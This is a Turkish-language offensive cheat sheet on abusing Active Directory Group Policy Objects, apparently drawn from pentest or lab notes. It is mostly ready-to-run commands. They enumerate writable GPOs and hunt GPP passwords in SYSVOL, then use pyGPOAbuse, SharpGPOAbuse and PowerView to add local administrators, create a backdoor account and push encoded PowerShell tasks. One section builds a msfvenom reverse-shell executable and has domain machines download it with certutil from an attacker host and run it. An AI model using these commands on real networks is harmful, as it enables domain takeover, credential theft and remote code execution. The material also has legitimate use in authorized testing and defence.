# GPO İstismarı (GPO Abuse)

## Domain GPO'larını Arama
```powershell
Get-DomainGPO | Get-DomainObjectAcl | Where-Object {
    $_.ActiveDirectoryRights -match "WriteProperty|GenericWrite|GenericAll|WriteDacl" 
}
```

## GPO Bağlantısı (gPLink) ile OU Arama
```powershell
Get-DomainGPO -Identity "GPO-NAME" | Select-Object -ExpandProperty gpolink
```

## GPO Manipülasyonu 1 (Yerel Yönetici Ekleme)
```bash
python3 pygpoabuse.py 'warzone.oxsium.local/ShadowOperator:Oxsium_Lab123!' -gpo-name "GPO_ADINIZ" -command "net localgroup Administrators ShadowOperator /add" -dc-ip 192.168.1.10

python3 pygpoabuse.py 'warzone.oxsium.local/ShadowOperator:Oxsium_Lab123!' -gpo-id "31B2F340-016D-11D2-945F-00C04FB984F9" -command "net localgroup Administrators ShadowOperator /add" -dc-ip 192.168.1.10
```

## GPO Manipülasyonu 2 (Reverse Shell)
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.0.241 LPORT=12000 -f exe -o backup_service.exe

python3 pygpoabuse.py 'warzone.oxsium.local/ShadowOperator:Oxsium_Lab123!' -gpo-name "GPO_ADINIZ" -powershell -command "cmd /c certutil -urlcache -f http://192.168.0.241/backup_service.exe C:\Windows\Temp\svc.exe && C:\Windows\Temp\svc.exe"
```

---

## Keşif ve Numaralandırma (Enumeration)
```powershell
# Mevcut olarak uygulanan GPO'lar (kullanıcı + bilgisayar)
gpresult /r
gpresult /h report.html /f

# Domain'deki tüm GPO'ları listeleme (GroupPolicy modülü / RSAT gerektirir)
Get-GPO -All | Select DisplayName, Id, GpoStatus

# Belirli bir GPO için rapor oluşturma (XML/HTML)
Get-GPOReport -Guid <GUID> -ReportType Html -Path report.html

# Bir OU için devralma (inheritance) bilgisi
Get-GPInheritance -Target "OU=Workstations,DC=corp,DC=local"

# Resultant Set of Policy arayüzü
rsop.msc
```

### PowerView
```powershell
# Domain'deki tüm GPO'lar
Get-DomainGPO | Select displayname,name,gpcfilesyspath

# Belirli bir OU'ya uygulanan GPO'lar
Get-DomainOU -Properties name,gplink | Select name,gplink

# GPO ile dağıtılan yerel grup/kullanıcı eşlemeleri (Restricted Groups / GPP)
Get-DomainGPOLocalGroup

# Bir GPO'nun yerel grup ayarlarının hangi bilgisayarlara uygulandığını haritalama
Get-DomainGPOUserLocalGroupMapping -LocalGroup Administrators

# Belirli bir kullanıcıya/gruba bir yerde yerel yönetici yetkisi veren GPO'ları bulma
Get-DomainGPOUserLocalGroupMapping -Identity <user> -LocalGroup Administrators

# Tersine analiz: Belirli bir bilgisayarın yerel yöneticilerini hangi GPO'lar/gruplar kontrol ediyor
Find-GPOComputerAdmin -ComputerName dc01.corp.local

# Tersine analiz: Belirli bir kullanıcının GPO kaynaklı yetkilerinin geçerli olduğu yerler
Find-GPOLocation -UserName jdoe

# Bir GPO nesnesi üzerindeki ham ACL kayıtları
Get-DomainObjectAcl -SearchBase "CN=Policies,CN=System,DC=corp,DC=local" -ResolveGUIDs |
  Where-Object {$_.ActiveDirectoryRights -match "WriteProperty|GenericAll|GenericWrite|WriteDacl|WriteOwner"}
```

### BloodHound
```cypher
// Herhangi bir GPO üzerinde düzenleme yetkisine sahip hesaplar
MATCH (n)-[r:GenericAll|GenericWrite|WriteDacl|WriteOwner|WriteProperty]->(g:GPO)
RETURN n.name, type(r), g.name

// Yüksek değerli OU'lara bağlı GPO'lar
MATCH p=(g:GPO)-[:GPLink]->(o:OU)
WHERE o.highvalue = true
RETURN p

// Tam saldırı yolu: GPO istismarı ile Domain Admins grubuna ulaşabilenler
MATCH p = shortestPath((u:User)-[*1..]->(d:Group {name:"DOMAIN ADMINS@CORP.LOCAL"}))
WHERE NOT u.name = "DOMAIN ADMINS@CORP.LOCAL"
RETURN p
```

### Group3r
```powershell
group3r.exe -f output.log
```

### LDAP
```bash
# GPO kapsayıcı (container) nesnelerini numaralandırma
ldapsearch -x -H ldap://dc01.corp.local -D "user@corp.local" -w 'Pass123!' \
  -b "CN=Policies,CN=System,DC=corp,DC=local" "(objectClass=groupPolicyContainer)" \
  displayName gPCFileSysPath

# SYSVOL paylaşımını inceleme (genellikle Authenticated Users tarafından okunabilir)
smbclient //dc01.corp.local/SYSVOL -U corp.local/user
```

## İstismar Edilebilir GPO İzinlerini Bulma
```powershell
# PowerView tek satırlık komut: Mevcut kullanıcının (veya gruplarının) değiştirebileceği GPO'lar
$me = ([Security.Principal.WindowsIdentity]::GetCurrent()).User.Value
Get-DomainGPO | ForEach-Object {
    Get-DomainObjectAcl -Identity $_.name -ResolveGUIDs |
    Where-Object { $_.SecurityIdentifier -eq $me -and
                    $_.ActiveDirectoryRights -match "GenericAll|WriteDacl|WriteOwner|GenericWrite" }
}


Get-DomainObjectAcl -SearchBase "OU=Workstations,DC=corp,DC=local" -ResolveGUIDs |
  Where-Object {$_.ActiveDirectoryRights -match "WriteProperty" -and $_.ObjectAceType -match "GP-Link"}
```

## GPP / SYSVOL Kimlik Bilgisi Avı (MS14-025)
```powershell
# PowerSploit
Get-GPPPassword
Get-GPPAutologon

# Manuel arama
findstr /S /I cpassword \\dc01.corp.local\SYSVOL\corp.local\Policies\*.xml
```
```bash
# Linux karşılıkları
crackmapexec smb dc01.corp.local -u user -p pass -M gpp_password
gpp-decrypt <cpassword_blob>
```

## SharpGPOAbuse (.NET — En Yaygın)
```powershell
# Bir GPO'ya anlık zamanlanmış görev ekleme (sonraki yenilemede SYSTEM olarak çalışır) - bilgisayar hedefli
SharpGPOAbuse.exe --AddComputerTask --TaskName "Updater" --Author corp\jdoe `
  --Command "cmd.exe" --Arguments "/c net localgroup administrators corp\jdoe /add" `
  --GPOName "Default Domain Policy"

# Kullanıcı hedefli anlık görev (kullanıcı bağlamında çalışır)
SharpGPOAbuse.exe --AddUserTask --TaskName "Sync" --Author corp\jdoe `
  --Command "powershell.exe" --Arguments "-enc <base64payload>" `
  --GPOName "Workstation Policy"

# Bilgisayar başlangıç (startup) betiği ekleme
SharpGPOAbuse.exe --AddComputerScript --ScriptName "logon.bat" --ScriptContent "net user backdoor P@ss123 /add" `
  --GPOName "Workstation Policy"

# Restricted Groups üzerinden yerel yönetici ekleme
SharpGPOAbuse.exe --AddLocalAdmin --UserAccount corp\jdoe --GPOName "Workstation Policy"
```

## PowerView ile GPO İstismarı
```powershell
New-GPOImmediateTask -TaskName "Debug" -GPODisplayName "Workstation Policy" `
  -CommandLine "powershell.exe" -CommandArguments "-enc <base64payload>" -Force

# GPO nesnesinin sahipliğini alma
Set-DomainObjectOwner -Identity "Workstation Policy" -OwnerIdentity jdoe

# Ardından kendinize GenericAll yetkisi verme
Add-DomainObjectAcl -TargetIdentity "Workstation Policy" -PrincipalIdentity jdoe -Rights All

$gpLink = (Get-DomainOU -Identity "Workstations").gplink
Set-DomainObject -Identity "OU=Workstations,DC=corp,DC=local" `
  -Set @{gplink="[LDAP://CN={ATTACKER-GPO-GUID},CN=Policies,CN=System,DC=corp,DC=local;0]$gpLink"}
```

## pyGPOAbuse
```bash
python3 pygpoabuse.py corp.local/jdoe:'Pass123!' -gpo-id <GUID> -command "net localgroup administrators corp\\jdoe /add" -dc-ip 10.10.10.10
```

## İlke Uygulamasını Zorlama
```powershell
# Hedefte (zaten bir oturumunuz/komut yürütme erişiminiz varsa)
gpupdate /force

# Uzaktan (hedefte yönetici yetkisi gerektirir veya PowerView üzerinden)
Invoke-GPUpdate -ComputerName victim01.corp.local -Force
```
